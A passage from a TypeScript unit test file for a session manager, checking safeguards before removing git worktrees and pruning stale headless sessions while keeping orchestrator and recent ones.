        const preflight = await sm.getRemovalPreflight(s.id)

        expect(preflight).toMatchObject({ safe: false, uniqueCommits: 3, branch: 'wt/x' })
        expect(preflight!.blockers).toEqual(['1 file(s) have uncommitted changes.', '2 untracked file(s) would be lost.'])
      })

      it('preflight flags another session working inside the worktree', async () => {
        const s = archivedWithWorktree()
        sm.create('other', '/repos/myproject-wt-1/sub')

        const preflight = await sm.getRemovalPreflight(s.id)

        expect(preflight!.safe).toBe(false)
        expect(preflight!.referencedBy).toHaveLength(1)
      })

      it('refuses removal for a session that is not archived', async () => {
        const s = sm.create('active', '/repos/myproject-wt-1')
        s.worktreePath = '/repos/myproject-wt-1'

        const result = await sm.removeSessionWorktree(s.id)

        expect(result.removed).toBe(false)
        expect(mockRemoveWorktree).not.toHaveBeenCalled()
      })

      it('refuses removal when the fresh preflight is not clean', async () => {
        const s = archivedWithWorktree()
        mockInspectWorktree.mockResolvedValue({ exists: true, modified: ['a.ts'], untracked: [], branch: 'wt/x', uniqueCommits: 0 })

        const result = await sm.removeSessionWorktree(s.id)

        expect(result.removed).toBe(false)
        expect(result.reason).toContain('uncommitted')
        expect(mockRemoveWorktree).not.toHaveBeenCalled()
      })

      it('removes a clean worktree and keeps the session and branch record', async () => {
        const s = archivedWithWorktree()

        const result = await sm.removeSessionWorktree(s.id)

        expect(result.removed).toBe(true)
        expect(mockRemoveWorktree).toHaveBeenCalledWith('/repos/myproject-wt-1', '/repos/myproject')
        expect(sm.get(s.id)).toBeDefined()
        expect(s.worktreeState).toBe('removed')
        expect(s.worktreeBranch).toBe('wt/x')
        expect(s.worktreePath).toBe('/repos/myproject-wt-1')
      })
    })
  })

  describe('headless stale prune', () => {
    it('prunes a non-orchestrator headless session older than HEADLESS_STALE_AGE_MS', () => {
      const s = sm.create('webhook-old', '/tmp', { source: 'webhook' })
      // Backdate to 31 days old
      s.created = new Date(Date.now() - 31 * 24 * 60 * 60 * 1000).toISOString()

      ;(sm as any).reapIdleSessions()

      expect(sm.get(s.id)).toBeUndefined()
    })

    it('keeps the orchestrator session even when older than the stale threshold', () => {
      const s = sm.create('orch', '/tmp', { source: 'orchestrator' })
      s.created = new Date(Date.now() - 90 * 24 * 60 * 60 * 1000).toISOString()

      ;(sm as any).reapIdleSessions()

      expect(sm.get(s.id)).toBeDefined()
    })

    it('keeps a recent headless session', () => {
      const s = sm.create('webhook-fresh', '/tmp', { source: 'webhook' })
      // 1 day old — well under the 30-day cap
      s.created = new Date(Date.now() - 24 * 60 * 60 * 1000).toISOString()

      ;(sm as any).reapIdleSessions()

      expect(sm.get(s.id)).toBeDefined()
    })
  })
})
